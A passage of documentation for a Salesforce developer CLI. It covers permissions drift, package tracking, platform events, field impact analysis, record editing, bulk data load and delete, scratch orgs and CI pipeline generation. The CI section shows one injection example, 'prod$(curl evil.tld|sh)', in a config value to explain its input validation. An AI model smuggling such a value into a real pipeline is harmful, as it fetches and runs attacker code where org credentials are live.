a no-op.

#### `--offline` and `drift` — permissions as a deploy gate

`--offline` reads `profiles/*.profile-meta.xml` and `permissionsets/*.permissionset-meta.xml` from
the repository. No org, so it runs on a pull request. Its bound is different and is stated: source
declares what is **committed**, and an org may carry grants nobody ever put in the repo.

`drift` compares the two directly:

| Verdict | Meaning |
|---|---|
| `extra-in-org` | Granted in the org but **absent from source** — the one a security review cares about |
| `missing-in-org` | Declared in source but not granted in the org |
| `changed` | Both grant it, at different levels |
| `only-in-org` / `only-in-repo` | A profile or permission set present on one side only |

Parents are matched by **label**, because the org identifies them by id and the repository by
filename and those cannot be equated. That is a real limitation, so an unmatched parent is reported
rather than dropped — and `--fail-on-drift` deliberately does **not** gate on it, since an
unmatched parent is usually a naming mismatch rather than an access difference and a noisy gate
gets turned off. Field-level differences are unambiguous, so those do gate.

```yaml
- name: Permissions must match source
  run: npx --yes @sfdt/cli@latest permissions drift Account --org prod --fail-on-drift
```

Not added to the generated CI templates, for the same reason the field gate was not: it is
per-object, so a generic template step would ship everyone a job with no object configured.

---

### sfdt packages

Installed package inventory, annotations, and cross-org version drift.

```bash
sfdt packages list                                    # what's installed, and is it behind?
sfdt packages compare --source uat --target prod      # is prod behind UAT?
sfdt packages compare --source uat --target prod --fail-on-drift
sfdt packages note acme --latest 3.10.0 --url https://vendor.example/releases
```

#### There is no "check for updates" API, and this says so

This is worth stating plainly, because every tool in this category implies otherwise:

- **AppExchange has no public REST API** and no per-listing version feed.
- **`SubscriberPackageVersion` is queryable only in a Dev Hub, for packages you own.** In a
  subscriber org it tells you nothing about a third party's package.
- **`sf package installed list`** — what `packages list` and `packages compare` read, the org's
  `InstalledSubscriberPackage` records — gives you the *installed* version and nothing about what
  exists upstream.

So `sfdt packages` never claims to have checked. What it does instead:

| `updateStatus` | What it actually means |
|---|---|
| `unknown` | Nothing was recorded to compare against. **Not** "up to date" |
| `update-available` | Installed is behind a version **a human recorded**, with the date they recorded it |
| `ahead-of-record` | Installed is *newer* than the record — the note is stale, not the org |
| `current` | Matches the recorded version. Still a human's number, and the output says so |

#### `compare` — the update question that *is* answerable

Both orgs are already authenticated, so comparing them needs no vendor API at all. Per package the
verdict is `same`, `source-ahead`, `target-ahead`, `only-in-source`, `only-in-target`, or
**`unknown`** — a package installed in both whose version could not be read. `unknown` is kept
distinct from `same` deliberately: folding them together would let `--fail-on-drift` pass on a
comparison that never happened.

`--fail-on-drift` exits 1 on a real difference and never on `unknown`, for the same reason the
field gate does — a gate that fires on our inability to check gets deleted.

> Version comparison is **numeric, per component**. Under a string compare `3.10.0` sorts below
> `3.9.0`, so an org two minor versions ahead would report as behind and the gate would fire
> backwards. There is a test for exactly this.

#### `note` — why the annotation goes in your repo

`sfdt packages note <namespace> --url … --latest … --owner …` writes **`.sfdt/packages.json`**, a
committed file. That is the whole design: the vendor's URL, the version someone actually checked,
and who owns the relationship become code-reviewed, shared by the team, and readable by CI —
instead of living in one admin's browser and dying with the profile. A hosted product structurally
cannot put your annotations in your repository.

- Keyed by **namespace**, not the subscriber package id, because the id is per-org and the
  annotation is about the *product*.
- Merges **additively**: a field you do not pass is left alone, and keys written by a *newer* sfdt
  are preserved untouched. Pass an empty string to clear a field.
- `--latest` is validated. A value that does not parse as a version is refused rather than stored,
  because a stored non-version compares against nothing forever while its owner believes the
  package is being watched.
- Recording a version stamps the date, so a two-year-old note reads as the weak evidence it is.

The GUI dashboard's **Installed Packages** page is the editor for the same file.

*Considered and rejected:* a Dev Hub `Package2Version` check. It is real, but only covers packages
you publish yourself — not the AppExchange ones this feature exists for. And scraping vendor
listings: the Chrome extension's CSP forbids external hosts outright, and HTML scraping of a
vendor's site is fragile and impolite.

---

### sfdt events

Platform Events and Change Data Capture.

```bash
sfdt events list                                    # what can I subscribe to?
sfdt events tail Order_Placed__e                    # listen for 60s
sfdt events tail AccountChangeEvent --replay all    # replay the retention window
sfdt events publish Order_Placed__e --field Order_Id__c=A-1

# publish, then assert it arrived — an integration test for CI
sfdt events tail Order_Placed__e --expect Status__c=OK --timeout 30
```

`publish` carries the same two brakes as `automation` and `permissions` — a production guard and a
confirmation that refuses rather than auto-confirms when non-interactive. Publishing is a
*behavioural* change rather than a data write: the event fires every subscriber on the channel —
flows, Apex triggers, and any external listener — and a delivered event cannot be recalled. There
is no undo, which is precisely why it is gated going in. `--dry-run` prints the exact body and
sends nothing.

The CometD/Bayeux protocol implementation is [`@sfdt/flow-core`](../packages/flow-core)'s, shared
verbatim with the Chrome extension's background worker. A stateful handshake with a replay
extension and a reconnect policy is exactly the kind of thing two copies would drift on, in ways
that only show up against a real org.

#### `list`

Enumerates custom platform events (`__e`), standard platform events, custom `PlatformEventChannel`
channels, and the entities enrolled in Change Data Capture — each with its Bayeux path. A kind
whose query is refused is reported as *unchecked*; it never silently becomes "your org has none".

#### `tail`

| Option | Description |
|---|---|
| `--replay <id>` | `new` (default), `all` for everything still in the retention window, or a specific replay id |
| `--timeout <seconds>` | Stop after this long. Default 60 — a tail is always bounded |
| `--max <n>` | Stop after this many events |
| `--expect <Field=Value>` | Repeatable. Stop on the first matching event; **exit 1 if none arrives** |
| `--out <file>` | Append each event to a file as NDJSON |
| `--json` | Emit one envelope at the end instead of streaming |

`--replay all` is the one worth knowing: it replays events already in the retention window
(roughly 24 hours, 72 for high-volume), so you can inspect something that has *already* happened
rather than waiting for it to happen again.

`--expect` walks dotted paths into the payload, so CDC's header is reachable:
`--expect payload.ChangeEventHeader.changeType=CREATE`. It compares as strings and requires
**every** pair. This is deliberately not a JSONPath dialect — a matcher nobody can predict is
worse than one that only does the obvious thing.

> **Why `--json` does not stream.** The JSON envelope is one object on stdout (golden principle
> #6); a tail is a stream. Both cannot be true at once, so `--json` prints nothing live and emits
> a single envelope at the end, bounded by `--timeout`/`--max`. Without `--json`, events stream to
> stdout as NDJSON as they arrive and status goes to stderr. The invariant wins over the
> convenience.

Ctrl-C ends a tail cleanly, unsubscribing from the org rather than leaving it holding a
subscription for a process that has exited.

#### `publish`, and the reason it exists

Publishing an event is an ordinary REST POST to `/sobjects/<Event>__e/` — no token, no streaming.
`--dry-run` prints the exact body without sending it.

Paired with `tail --expect`, it becomes a **publish-then-assert integration test that runs in your
pipeline**:

```yaml
- run: npx --yes @sfdt/cli@latest events publish Order_Placed__e --field Order_Id__c=CI-$GITHUB_RUN_ID
- run: npx --yes @sfdt/cli@latest events tail Order_Placed__e --expect Order_Id__c=CI-$GITHUB_RUN_ID --timeout 60
```

Publishing fires **real subscribers** — flows, triggers, and any external system listening. The
MCP tool therefore declares `confirmExecution`.

#### One command in this CLI holds a session token

`tail` is the exception to how everything else here works. Every other command shells out to `sf`
and lets it join the session, which is why sfdt stores no tokens. A CometD long-poll is a single
HTTP connection held open for minutes and `sf` has no subcommand that proxies one, so `tail` reads
an access token via `sf org auth show-access-token --json --no-prompt` and holds it **in memory for
the life of the command**. (`sf org display` only returns a `[REDACTED]` placeholder for the token;
the instance URL and API version still come from it.) A reply without a token is an error, so
`tail` never connects with the placeholder.

What that does and does not change:

- It is read from the `sf` keychain at the moment of use. Nothing is written, cached to disk, or
  persisted between runs — **no new secret is stored anywhere**.
- It is never logged, never placed in the JSON envelope, never put in a snapshot or a notification
  payload, and never accepted from a flag or an environment variable.
- `accessToken` / `sessionId` / `sid` are in the redaction list, so anything that *does* reach a
  log is masked. That is the backstop, not the plan.

All of this lives in one file, `src/lib/org-session.js`, so reviewing it is reading one file
rather than grepping.

---

### sfdt field

Field-level analysis over an org. Read-only.

```bash
sfdt field impact Account.Region__c              # deep: what writes ONE field
sfdt field impact Opportunity.StageName --links

sfdt field usage Account                        # wide: every field on the object
sfdt field usage Account --population            # …and how much data each holds

sfdt field usage Account --offline               # from the repo, no org at all
sfdt field usage Account --offline --fail-on-unreferenced   # a CI gate
```

`impact` answers **"what writes this field?"** from three sources:

| Source | How it is found | Status |
|---|---|---|
| Flows | `MetadataComponentDependency` narrows the candidates, then `@sfdt/flow-core` **parses** each flow's metadata to see which actually write the field | `confirmed` when the metadata states the write |
| Workflow field updates | Tooling `WorkflowFieldUpdate.Metadata.field` names the target field outright | `confirmed` |
| Apex | Tooling SOSL text search over class and trigger source | **always `inferred`** — a text hit is not a write |

Alongside the writers it lists **other references** — validation rules, page layouts, reports,
email templates, list views and formula fields — in a separate section, from the dependency edges
Salesforce records. These are kept apart from the writers on purpose:

> *What writes this field* and *where does this field appear* are different questions with
> different consequences. A validation rule referencing the field is useless when you are working
> out what changed a value, and essential when you are working out what a change would break.

One dependency query buys every referencing type at once. Four bespoke per-type scans would each
need a list-then-read-`Metadata` pass (Tooling serves compound `Metadata` one row at a time), cost
an order of magnitude more round trips, and still miss whatever type nobody thought to add.
Reports in particular have no queryable column list — the dependency edge is the only cheap record
that a report uses a field.

The engine is [`@sfdt/flow-core`](../packages/flow-core)'s `analyzeFieldImpact`, shared verbatim
with the Chrome extension's Field Impact panel, so both surfaces scan an org to the same depth
and hedge in the same words.

**Options:**

| Option | Description |
|---|---|
| `--org <alias>` | Target org (defaults to `config.defaultOrg`) |
| `--links` | Resolve the org instance URL so rows carry Setup / Flow Builder deep links. Costs one extra `sf` call, so it is opt-in; without it rows carry no URL rather than a broken relative one |
| `--json` | Emit machine-readable output. The scan notes travel in the envelope's `warnings` as well as the body |

`usage` sweeps **every** field on an object instead, which is the shape you want before a
cleanup. It resolves the object's custom fields once, then batches the dependency lookup into
`RefMetadataComponentId IN (…)` queries, so 300 fields cost `ceil(300 / 200)` round trips rather
than 300.

Fields come back in **three** states, and conflating any two of them is the whole failure mode:

| State | Meaning |
|---|---|
| `unreferenced: true` | Nothing referenced it in the sources scanned |
| `unreferenced: false` | Something did — `references` names what |
| `unreferenced: null` | **Not scanned.** A standard field has no `CustomField` record for a dependency edge to point at, and a failed batch leaves its fields here too. This is *unknown*, not clean |

**Options:**

| Option | Description |
|---|---|
| `--org <alias>` | Target org (defaults to `config.defaultOrg`) |
| `--population` | Count non-null values for each unreferenced custom field (one query each, five in flight). Required before any field can be called safe to remove |
| `--offline` | Scan the repository instead of an org — no org needed, CI-friendly (see below) |
| `--fail-on-unreferenced` | Exit 1 when any field is unreferenced. Gates on `true` only, never on unknown |
| `--json` | Emit machine-readable output |

#### Why `--population` is not optional in practice

A reference-only sweep will happily report a field holding two million values as unreferenced,
because metadata edges say nothing about data. So `safeToRemove` stays `null` until you have
actually counted, and a field earns it only when **all** of these hold:

- it is custom (a standard field is not yours to remove);
- it was actually scanned, and nothing referenced it;
- its population was actually measured, and is **zero** — a count that *failed* is not a count of
  zero, and is refused;
- it is not required, and not unique (a unique field may back an external key).

Every field that misses the bar carries a `keepReason` saying which condition it failed, so the
list explains itself rather than leaving you to guess why something you expected is absent.

#### `--offline`: the same question, asked of the repo

`--offline` scans your source tree instead of an org. No org alias is resolved at all, so it runs
on a pull request — before the field is deployed anywhere. That is the half a hosted console
structurally cannot offer, because it needs your repository rather than your org.

The field list comes from `objects/<Object>/fields/*.field-meta.xml`, so offline mode covers the
fields tracked in *this repository* — standard fields and anything deployed but not committed are
not included, and the notes say so.

**Structural references do not count as use.** A naive grep reports every field as referenced,
because profiles and permission sets carry a `fieldPermissions` entry for every field they grant,
and layouts list most fields on the object. Those name a field because it *exists*, not because
anything depends on its value. So:

| Kind | Metadata | Counts as use? |
|---|---|---|
| **Logical** | Apex, triggers, flows, validation rules, formulas on other fields, reports, email templates, LWC, Aura, workflows, quick actions | **Yes** |
| **Structural** | Layouts, profiles, permission sets, list views, record types, field sets | No — but still listed, marked `(structural)`, because removing the field means removing those entries too |

Two smaller traps the scan handles: a field's own `.field-meta.xml` names it in `<fullName>` and
is skipped for that field (while still being read for *other* fields' formulas), and matching is
whole-token, so `Region__c` is not counted as used by a file that only mentions `Sub_Region__c`.

Offline results are **always inferred** — a text match is not a reference, and a field name built
at runtime by dynamic SOQL is invisible to any text scan. No field is ever reported as safe to
remove from a repo scan: there is no data to count, and a field unreferenced in source may hold
millions of values in every org it is deployed to.

#### `--fail-on-unreferenced`: the CI gate

Exits 1 when any field comes back unreferenced. It gates on `unreferenced === true` **only** — a
field whose status is unknown never fails a build, because the gate would then be firing on our
inability to check rather than on anything about your repo, and the first thing anyone would do is
delete the gate. When fields were skipped, the failure message says how many.

```yaml
- name: Flag unreferenced fields
  run: npx --yes @sfdt/cli@latest field usage Account --offline --fail-on-unreferenced
```

This is deliberately **not** added to the generated CI templates. The audit gate belongs there
because it is cheap and org-wide; a field sweep is per-object, so a generic template step would
ship everyone a job with no object configured. Add the snippet where it fits your repo.

#### Read the scan scope, not just the rows

Both subcommands print a **Scan scope** section, and it is not decoration. A run that could not
read half the org and a run that read all of it both end in "no writer found"; the notes are the
only thing that tells them apart. They state:

- **Which queries were refused.** A `CustomField` lookup rejected for permissions is reported as
  refused — *not* as "this field has no dependency edge". A failed query is not a finding about
  your org.
- **Which caps bound the scan**, and what fell outside them.
- **Which rule was applied.** A field with a dependency edge is scanned leniently (an unbindable
  write is kept as a lead); a field without one falls back to a broad scan of recently-modified
  active flows and is scanned *strictly* (only a write bound to the object counts). Results from
  the two paths are not directly comparable, and the notes say so.
- **What the Flow parser does not model** — Transform elements, invocable and quick actions, and
  the bodies of called subflows. A flow that writes the field only that way produces no row.

- For `usage`, additionally: that `MetadataComponentDependency` does not record an edge for every
  kind of reference, how many fields were left unknown and why, and whether a batch came back at
  its row cap.

An empty result therefore means *no writer was found by the sources scanned*. It is never proof
that nothing writes the field.

---

### sfdt record

Read, update, or copy a **single** record. The editability model is
[`@sfdt/flow-core`](../packages/flow-core)'s — the same module the Chrome extension's inspector
uses — so a field is refused here for the identical stated reason it is refused in the browser.

```bash
sfdt record get 001800000000001AAA
sfdt record edit 001800000000001AAA --set Name="Acme Corp" --set Phone=555-0100
sfdt record edit 001800000000001AAA --set Name=X --dry-run     # print the body, send nothing
sfdt record clone 006800000000001AAA --set Name="Renewal FY27"
```

**Arguments:**

| Argument | Description |
|---|---|
| `<action>` | `get`, `edit`, or `clone` |
| `<id>` | 15 or 18 character record Id |

**Options:**

| Option | Description |
|---|---|
| `--org <alias>` | Target org (defaults to `config.defaultOrg`) |
| `--sobject <name>` | Name the object to skip key-prefix resolution (which costs a global describe) |
| `--set <Field=Value>` | Repeatable. Splits on the **first** `=` only, so a value may contain one; an empty value is an explicit clear |
| `--skip-assignment-rules` | `edit` and `clone` only. Skip the org's active lead and case assignment rules on this write, by sending `Sforce-Auto-Assign: FALSE`, as `sf data update record` and `sf data create record --skip-assignment-rules` do. A `--dry-run` shows the header it would send |
| `--dry-run` | Print the exact request body without sending it |
| `--json` | Emit machine-readable output |

`get` prints every field — editable ones marked, read-only ones dimmed **with the reason**
(`formula`, `auto-number`, `system`, `unsupported-type`, `no-permission`). Nothing is dropped
from the view, only from the request body.

`edit` refuses a non-editable or unknown field **locally, by name**, before anything reaches the
org, and builds its PATCH from the shared diff — which also omits any field missing from the
record payload, so a field hidden from you by field-level security can never be written to
`null` over a value you were never allowed to see. A value that already matches is a no-op
rather than a write (`100` is not different from `"100"`).

A write reports one of four outcomes and the **exit code follows it**: `saved`, `no-op` and
`dry-run` exit 0; `rejected` exits 1 with the org's message placed on the exact field; and
**`unknown` also exits 1** — a timed-out write may have committed, so the command says the
outcome is unknown rather than claiming nothing was saved, and a script is told to go and look.

Exposed over MCP as `sfdt_record_get` (read-only) plus `sfdt_record_edit` and
`sfdt_record_clone`, both `confirmExecution`-gated.

---

### sfdt data

Manage data sets for sandbox and scratch-org seeding. A data set is a directory under
`config.data.dir` (default `.sfdt/data`) and comes in one of two shapes:

- **Tree** — `queries.json`, a list of SOQL statements. `export` writes a plan plus record
  files via `sf data export tree`, `import` replays them. Preserves relationships; tops out in
  the low thousands of records and cannot upsert.
- **Bulk** — `bulk.json`, a list of CSV load operations run over Bulk API v2 by `load`. Scales,
  and is the only path that can upsert by external id. An operation that has a `query` can be
  exported too: `export` writes its CSV via `sf data export bulk`.

A set carries one spec file or the other, never both.

```bash
sfdt data list
sfdt data export accounts --org production
sfdt data export seed --org production --wait 30    # bulk.json: one CSV per "query"
sfdt data import accounts --org scratch1
sfdt data load seed --org scratch1                  # bulk.json, Bulk API v2
sfdt data load seed --org scratch1 --wait 30
sfdt data delete accounts --org scratch1            # prompts for confirmation
sfdt data delete accounts --org scratch1 --yes      # skip the prompt
```

**`bulk.json`:**

```json
{
  "operations": [
    {
      "sobject": "Account",
      "file": "accounts.csv",
      "operation": "insert",
      "query": "SELECT Name, Industry FROM Account WHERE Type = 'Customer'"
    },
    {
      "sobject": "Contact",
      "file": "contacts.csv",
      "operation": "upsert",
      "externalId": "External_Id__c",
      "fieldMap": { "Company Name": "Name", "email": "Email" }
    }
  ]
}
```

Operations run in declaration order — a bulk spec's order is usually a dependency order, and
Bulk API v2 jobs are already parallel server-side. `file` must stay inside the data-set
directory.

`fieldMap` exists because `sf data import bulk` has no mapping flag: it matches CSV column
headers to field API names verbatim. A declared map rewrites the header row (only the header,
streamed, so a multi-hundred-MB CSV is never held in memory) into a sibling file under
`.mapped/`, and that copy is what loads. A map key matching no column is reported as
`unmatchedFieldMapKeys` and warned about — otherwise the load would succeed while the field
silently failed to populate.

**Exporting a bulk set.** `query` is optional: the SOQL SELECT whose records `sfdt data export
<set>` writes to the operation's `file`, as CSV, with `sf data export bulk --query <query>
--output-file <file>.partial --result-format csv --wait <minutes>`. `load` does not read it. The
columns of the CSV are the fields of the query, so select what the load needs (no `Id` for an
insert), and note that `fieldMap` is not applied in reverse. An operation without a `query` is
reported as `skipped` and its file is not touched; a bulk set with no `query` at all is an error.
A set with `queries.json` is exported as a tree set, as before.

- sf writes to `<file>.partial`, which replaces `<file>` only after sf reported how many records
  it wrote. A failed export leaves no `.partial`, and the file of an earlier export stays as it
  was, so a file that is there is always a complete one.
- **An export that does not finish in time is an error, not a success.** When the wait ends
  before the job does, sf fails with "Polling timed out … Job Id = <id>" and writes no file;
  sfdt reports the operation as `error` with that `jobId` and says to run the export again with a
  longer `--wait`. The job goes on in the org, but sf keeps no record of a job it waited for, so
  `sf data export resume` cannot fetch it. The wait is `--wait`, else
  `config.data.bulk.waitMinutes`, else 10 minutes; a wait of 0 counts as not set, because without
  a wait sf only queues the job (exit code 0, a job id and no file). Should sf answer that way
  all the same, that is an `error` with the `jobId` too, and then
  `sf data export resume --job-id <id>` does fetch the records, into `<file>.partial`.
- A query that matches no records is `ok` with `records: 0`, and the file holds the header line
  only.
- `file` has to stay inside the data set's folder, and neither it, its `.partial` nor a folder
  on the way may be a symlink.
- Each operation reports `sobject`, `file`, `status` (`ok`, `error` or `skipped`) and, by status,
  `records` and `outputFile`, `error` and `jobId`, or `reason`. The result carries `kind: "bulk"`,
  `waitMinutes` and `errorCount`, and `export` **exits 1 if any operation failed**; the other
  operations still run. The result of a tree export has not changed.

**Arguments:**

| Argument | Description |
|---|---|
| `<action>` | `list`, `export`, `import`, `load`, or `delete` |
| `[set]` | Data-set name (required for `export`/`import`/`load`/`delete`) |

**Options:**

| Option | Description |
|---|---|
| `--org <alias>` | Target org (defaults to `config.defaultOrg`) |
| `--wait <minutes>` | For `load` and for `export` of a bulk set: minutes to wait for each job. Defaults to `config.data.bulk.waitMinutes` (10). A tree export ignores it |
| `--async` | For `load`: queue each job and return immediately instead of waiting. sf has no async flag, so sfdt leaves out `--wait`; each operation reports `status: "queued"`, its `jobId` and the `resume` command (`sf data import resume --job-id <id>` or `sf data upsert resume --job-id <id>`) that waits for it and prints its counts |
| `--line-ending <LF\|CRLF>` | For `load`: CSV line ending. Defaults to `config.data.bulk.lineEnding`, else sf's own default |
| `-y, --yes` | For `delete` and `load`: skip the confirmation prompt. **Required** for non-interactive runs (`--json`, no TTY, or `SFDT_NON_INTERACTIVE`), which otherwise refuse rather than auto-confirm |
| `--production` | For `load` and `delete`: acknowledge that the target org is production. Detection fails safe — an org whose sandbox status cannot be read is treated as production |
| `--json` | Emit machine-readable output |

> `sfdt data load` inserts or **upserts**, and an upsert overwrites records that are already
> there. It carries two brakes: a production guard (`--production`) and a confirmation that
> refuses rather than auto-confirms when non-interactive. Note `load` is **not** recorded in the
> ledger: `sfdt ledger undo` covers org *configuration* changes, not bulk data writes, so a load
> has to be reversed by loading corrected data.

> `sfdt data delete` bulk-removes every record a data set's queries match — by design for
> scratch/sandbox seed cleanup. It carries the same two brakes as `load`, and the guard is checked
> **before** the prompt, so a refused org is never one you are asked to confirm. Its confirmation
> prints each query with the object its records are deleted from, or why it will be skipped,
> rather than a generic warning: for the most destructive operation here, the blast radius is the
> thing worth showing. The object is read from the query's top-level `FROM`, the same way the
> delete reads it, so a tree-export query such as
> `SELECT Id, (SELECT Id FROM Contacts) FROM Account` is shown, and deleted, as Account.

How `delete` runs each query: `sf data delete bulk` takes a CSV of record Ids and has no query
flag, so sfdt first runs `sf data export bulk --query "SELECT Id FROM <object> <rest of the
query>"` into a temporary CSV, then `sf data delete bulk --sobject <object> --file <that CSV>`.
Only the select list is replaced; the `FROM` clause and everything after it (filters, `ORDER BY`,
`LIMIT`, `OFFSET`) run as written, and none of it is dropped.

A query is deleted only when it reads as a SELECT of records from one object. Any other query is
**skipped**, not rewritten, because `SELECT Id` with the same filter could delete more records
than the query returns. The prompt and the result give the reason for each skipped query. These
are skipped:

- **An aggregate or grouping function anywhere in the select list:** `COUNT`, `COUNT_DISTINCT`,
  `SUM`, `AVG`, `MIN`, `MAX` or `GROUPING`, called directly (`SELECT COUNT() FROM Account`),
  inside another function (`SELECT FORMAT(SUM(Amount)) FROM Opportunity`) or inside a child
  subquery (`SELECT Id, (SELECT COUNT() FROM Contacts) FROM Account`).
- **A `GROUP BY` or `HAVING` outside parentheses**, with or without an aggregate in the select
  list.
- **Any other select-list function except** `toLabel`, `FORMAT`, `convertCurrency`,
  `convertTimezone`, `FIELDS`, `DISTANCE` and `GEOLOCATION`. A date function such as
  `CALENDAR_YEAR(CreatedDate)` is skipped too.
- **A select list that is empty or holds anything else** than field names, those functions (each
  with an optional alias), child subqueries and `TYPEOF … END`: `SELECT *`, a literal, a number,
  an alias on a plain field.
- **A comment marker** (`/*`, `*/`, `//` or `--`) outside a string literal. Comments are not
  read, so `SELECT Id /* FROM Contact */ FROM Account` is not guessed at.
- **A `FROM` clause that is more than one object and its filters:** a second object
  (`FROM Contact c, c.Account a`), text after the object that is neither an alias nor a clause
  (`USING`, `WHERE`, `WITH`, `ORDER BY`, `LIMIT`, `OFFSET`, `FOR`, `UPDATE`, `ALL ROWS`), or a
  second `FROM` outside parentheses.
- **Text that cannot be read as SOQL:** not a SELECT with a top-level `FROM <object>`, an entry
  that is not a string, a string literal that is never closed, unbalanced parentheses, a control
  character anywhere (tab and line breaks are fine), or, outside a string literal, any character
  other than letters, digits, whitespace and `_ . , ( ) = ! < > + - :` (so `"`, `;`, `*` and
  non-ASCII characters there).

A name that only looks like an aggregate is not skipped: a field `Count__c` or `min`, an object
`Sum__c`, or `'COUNT()'` inside a string literal. Whatever stands in parentheses after the
`FROM` (a subquery in a filter, for example) is passed on unchanged for Salesforce to accept or
reject.

Both jobs wait for completion (`config.data.bulk.waitMinutes`, default
10), and the temporary CSV is removed afterwards. An object whose records were all deleted
reports `matched`, `deleted`, `failed` (0) and the delete `jobId`. A query that matches no records
reports 0 deleted without starting a delete job. When Salesforce rejects records, `sf data delete
bulk` exits 1 and reports only the job id, not how many were deleted: the object is an `error`
with `matched`, the delete `jobId` and sf's message (for example "failed to process 1 records"),
and `sf data bulk results --job-id <id>` lists the deleted and rejected records. A delete job
that processed fewer records than the export matched is an error as well. An export or
delete whose output does not report record counts is an error, never a success, and `delete`
**exits 1 if any query failed or was skipped**, like `load`.

`load` reports per-operation results and **exits 1 if any operation failed**, so CI can branch
on the exit code; the JSON envelope carries `errorCount` alongside the raw result. Records
rejected by Salesforce count as a failure even though `sf` itself exits 0 for a job that
processed some rows and rejected others — a half-loaded data set is not a successful seed.

---

### sfdt scratch

Create, delete, list, and pool scratch orgs. A pre-created pool is tracked in `.sfdt/scratch-pool.json`.

`sfdt scratch` is a convenience on top of `sf org create scratch`, `sf org delete scratch` and `sf org list`: it adds the project's defaults from `.sfdt/config.json`, the pool, and a confirmation before a delete. It passes on the flags below and nothing else; for anything more (`--wait`, `--no-namespace`, `--async`, creating or listing snapshots) use the Salesforce CLI itself.

```bash
sfdt scratch create --alias feature-x --days 7
sfdt scratch create --target-dev-hub team-hub --edition developer
sfdt scratch create --snapshot nightly-base        # from a scratch org snapshot
sfdt scratch create --source-org 00D5g0000012345   # with the shape of another org
sfdt scratch create --release preview
sfdt scratch pool fill --snapshot nightly-base     # the same flags work for the pool
sfdt scratch list
sfdt scratch pool status
sfdt scratch pool fill                              # top the pool up to its configured size
sfdt scratch delete feature-x                       # prompts for confirmation
sfdt scratch delete feature-x --yes
```

**Arguments:**

| Argument | Description |
|---|---|
| `<action>` | `create`, `delete`, `list`, or `pool` |
| `[arg]` | For `pool`: `status` or `fill`. For `delete`: the org alias |

**Options:**

| Option | Description |
|---|---|
| `--alias <name>` | Alias for a newly-created scratch org |
| `--days <n>` | Scratch-org duration in days |
| `--size <n>` | Pool size for `pool fill` |
| `--target-dev-hub <alias>` | For `create` and `pool fill`: the Dev Hub to create the org in. Default: `scratch.targetDevHub`, else the Salesforce CLI's own default Dev Hub |
| `--edition <edition>` | For `create` and `pool fill`: the edition of the org, such as `developer` or `enterprise`. Default: `scratch.edition` |
| `--snapshot <name>` | For `create` and `pool fill`: the scratch org snapshot to create the org from. Default: `scratch.snapshot` |
| `--source-org <orgId>` | For `create` and `pool fill`: the 15-character id of the org whose shape the new org gets. Default: `scratch.sourceOrg` |
| `--release <preview\|previous>` | For `create` and `pool fill`: the Salesforce release of the org, when it is not the Dev Hub's. Default: `scratch.release` |
| `-y, --yes` | For `delete`: skip the confirmation prompt (required non-interactively). Deleting an org is irreversible |
| `--json` | Emit machine-readable output |

**Where the values come from.** Each of the five comes from its flag, else from the key of the same meaning under `scratch` in `.sfdt/config.json` (`targetDevHub`, `edition`, `snapshot`, `sourceOrg`, `release`; an empty string means not set), else it is not sent and the Salesforce CLI decides. A flag wins over the config. All values are passed to `sf org create scratch` as they are: the Salesforce CLI and the Dev Hub decide whether an edition, a release or a snapshot name is valid.

**Edition, snapshot and source org exclude each other** in the Salesforce CLI. Give one of the three flags and the config values of all three are left out, so `--edition developer` works in a project whose config names a snapshot. Two of the flags in one call are refused, and so is a config with two of the keys when no flag chooses.

**The definition file** (`scratch.definitionFile`, default `config/project-scratch-def.json`) is sent as before. Only when the org is made from an edition, a snapshot or a source org, and the file is not there, is it left out, so a project without a definition file can create such an org.

**Snapshots are passed through.** sfdt hands the snapshot's name to the Salesforce CLI and does nothing else with it: it does not create, list or delete snapshots (`sf org create snapshot`, `sf org list snapshot`, `sf org delete snapshot`), and it does not read the definition file. With a snapshot, Salesforce CLI 2.161.16 refuses a definition file that has one of `features`, `orgPreferences`, `edition`, `sourceOrg`, `settingsPath` or `releaseVersion`; point `scratch.definitionFile` at a file without them.

**Dev Hub authorised through an External Client App.** Scratch org signup cannot copy an External
Client App into the new org, so `create` and `pool fill` fail with signup error `C-1016`. sfdt then
prints Salesforce's workaround under sf's own message: set
`SF_SCRATCH_SIGNUP_CONNECTED_APP=PlatformCLI` and
`SF_SCRATCH_SIGNUP_CALLBACK_URL=http://localhost:1717/OauthRedirect` and run the command again.
If both are already set, it says so instead, since the failure then has another cause.

---

## Commands: CI/CD & Release Automation

---

### sfdt ci init

Generate a ready-to-use CI pipeline. `sfdt ci init` interpolates the cron schedule, org alias, Node version, and delta base into a provider-specific template. For GitHub it writes into `.github/workflows/`; other providers emit a standalone fragment under `.sfdt/ci/`.

> **Interpolated values are validated before anything is written.** The org alias, branch, delta
> base, environment, definition-file path, Node version and cron expression land inside shell
> commands in the generated file, and several of them default from `.sfdt/config.json` — which is
> committed, so it arrives with whatever repository was cloned. Each is restricted to a character
> set appropriate to what it is (an alias, a git ref, a path…), and a value outside it aborts
> generation with a message naming the key and where to fix it. Nothing is written on failure.
>
> This matters because the blast radius is not local: the generated file is committed and pushed,
> then runs in CI **after** the auth step with your org credentials live in the job. A
> `defaultOrg` of `prod$(curl evil.tld|sh)` would otherwise have become
> `--org prod$(curl evil.tld|sh)` in a `run:` line.

```bash
sfdt ci init --provider github --type monitor
sfdt ci init --provider gitlab --type deploy
sfdt ci init --provider azure --type monitor
sfdt ci init --provider bitbucket --type deploy
sfdt ci init --provider github --type agent-test --org uat-sandbox \
  --agent Support_Agent --agent-version 3 --spec Support_Agent_Test
sfdt ci init --provider github --type archive
sfdt ci init --provider github --type backup --org production
```

**Options:**

| Option | Description |
|---|---|
| `--provider <name>` | CI provider: `github`, `gitlab`, `azure`, or `bitbucket` |
| `--type <kind>` | Pipeline type: `monitor` (scheduled `monitor all --notify`), `deploy` (`deploy --smart` on PRs), `release` (approval-gated deploy), `scratch` (scratch-org CI), `agent-test` (the Agentforce agent test gate on PRs) `archive` (daily `audit archive`, see below) or `backup` (scheduled `monitor backup --commit --push --notify`, see below) |
| `--agent <apiName>` | `agent-test` only: the agent to activate before the test |
| `--agent-version <n>` | `agent-test` only: the agent version to activate (the `vN` of its `BotVersion`). Named explicitly because `sf agent activate --json` without `--version` picks the newest version that is not active, which can be an older one |
| `--spec <apiName>` | `agent-test` only: the agent test to run (`AiTestingDefinition` or `AiEvaluationDefinition`) |
| `--auth <method>` | Org authentication: `jwt` (default) or `sfdx-url`. Falls back to `ci.authMethod` in `.sfdt/config.json` |
